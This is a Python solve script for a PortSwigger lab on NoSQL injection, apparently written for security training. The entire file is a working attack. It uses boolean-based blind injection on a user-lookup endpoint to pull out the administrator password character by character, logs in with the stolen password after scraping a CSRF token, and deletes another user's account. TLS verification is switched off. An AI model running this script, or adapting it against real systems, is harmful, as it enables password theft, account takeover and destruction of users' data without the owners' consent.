#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Exploiting NoSQL injection to extract data.

Extracts the administrator password character by character using boolean-based
blind injection into the /user/lookup endpoint, then deletes carlos.
"""

import argparse
import re
import string
import requests
import urllib3

urllib3.disable_warnings()

CHARSET = string.ascii_lowercase + string.digits


def check_char(lab_host: str, index: int, char: str) -> bool:
    payload = f"administrator'%26%26this.password[{index}]=='{char}"
    resp = requests.get(
        f"https://{lab_host}/user/lookup",
        params={"user": f"administrator'&&this.password[{index}]=='{char}"},
        verify=False,
    )
    return '"administrator"' in resp.text or '"username": "administrator"' in resp.text


def extract_password(lab_host: str) -> str:
    password = ""
    index = 0
    print("[*] Extracting administrator password...")
    while True:
        found = False
        for char in CHARSET:
            if check_char(lab_host, index, char):
                password += char
                print(f"[+] Position {index}: {char}  →  {password}")
                found = True
                break
        if not found:
            break
        index += 1
    return password


def delete_carlos(lab_host: str, password: str) -> None:
    session = requests.Session()
    session.verify = False

    resp = session.get(f"https://{lab_host}/login")
    csrf = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    csrf_token = csrf.group(1) if csrf else ""

    session.post(
        f"https://{lab_host}/login",
        data={"csrf": csrf_token, "username": "administrator", "password": password},
    )
    resp = session.get(f"https://{lab_host}/admin/delete?username=carlos")
    print("[+] Carlos deleted." if resp.status_code in (200, 302) else f"[-] {resp.status_code}")


def main():
    parser = argparse.ArgumentParser(
        description="NoSQL blind injection — extract admin password and delete carlos"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    password = extract_password(args.lab_host)
    if password:
        print(f"[+] Administrator password: {password}")
        delete_carlos(args.lab_host, password)
    else:
        print("[-] Could not extract password.")


if __name__ == "__main__":
    main()
